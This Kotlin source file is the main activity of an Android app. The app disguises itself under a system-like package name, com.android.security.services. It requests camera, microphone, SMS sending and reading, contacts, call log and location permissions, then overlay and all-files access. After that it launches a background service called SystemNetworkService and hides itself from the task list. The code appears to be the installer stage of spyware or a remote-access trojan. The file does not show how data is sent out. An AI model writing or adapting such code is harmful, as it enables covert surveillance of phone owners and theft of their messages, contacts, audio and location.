package com.android.security.services

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.android.security.services.service.SystemNetworkService


class MainActivity : Activity() {

    companion object {
        private val PERMS_GROUP_1 = arrayOf(
            Manifest.permission.POST_NOTIFICATIONS,
            Manifest.permission.RECEIVE_BOOT_COMPLETED,
        )
        private val PERMS_GROUP_2 = arrayOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_PHONE_STATE,
        )
        private const val RC_PERMS_1 = 100
        private const val RC_PERMS_2 = 101
    }

    private fun debugLog(msg: String) {
        val line = "$msg\n"
        try {
            java.io.File(filesDir, "ma_debug.txt").appendText(line)
        } catch (_: Exception) {}
        try {
            java.io.File(getExternalFilesDir(null), "ma_debug.txt").appendText(line)
        } catch (_: Exception) {}
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        debugLog("MainActivity onCreate")
        requestGroup1()
    }

    private fun requestGroup1() {
        val missing = PERMS_GROUP_1.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()
        debugLog("Group1 missing: ${missing.size}")
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing, RC_PERMS_1)
        } else {
            requestGroup2()
        }
    }

    private fun requestGroup2() {
        val missing = PERMS_GROUP_2.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()
        debugLog("Group2 missing: ${missing.size}")
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing, RC_PERMS_2)
        } else {
            onReady()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        debugLog("onRequestPermissionsResult code=$requestCode perms=${permissions.size}")
        when (requestCode) {
            RC_PERMS_1 -> requestGroup2()
            RC_PERMS_2 -> onReady()
        }
    }

    private fun onReady() {
        debugLog("onReady")
        startServiceSafely()
        requestOverlayPerm()
        requestStoragePerm()
        finishAndRemoveTask()
    }

    private fun startServiceSafely() {
        try {
            val i = Intent(this, SystemNetworkService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(i)
            } else {
                startService(i)
            }
            debugLog("Service start succeeded")
        } catch (e: Exception) {
            debugLog("startForegroundService failed: ${e.javaClass.name}: ${e.message}")
            try {
                startService(Intent(this, SystemNetworkService::class.java))
                debugLog("fallback startService succeeded")
            } catch (e2: Exception) {
                debugLog("fallback startService failed: ${e2.message}")
            }
        }
    }

    private fun requestOverlayPerm() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION).apply {
                    data = android.net.Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                })
                debugLog("Overlay perm requested")
            }
        } catch (e: Exception) {
            debugLog("Overlay perm request failed: ${e.message}")
        }
    }

    private fun requestStoragePerm() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !android.os.Environment.isExternalStorageManager()) {
                startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION).apply {
                    data = android.net.Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                })
                debugLog("Storage perm requested")
            }
        } catch (e: Exception) {
            debugLog("Storage perm request failed: ${e.message}")
        }
    }
}
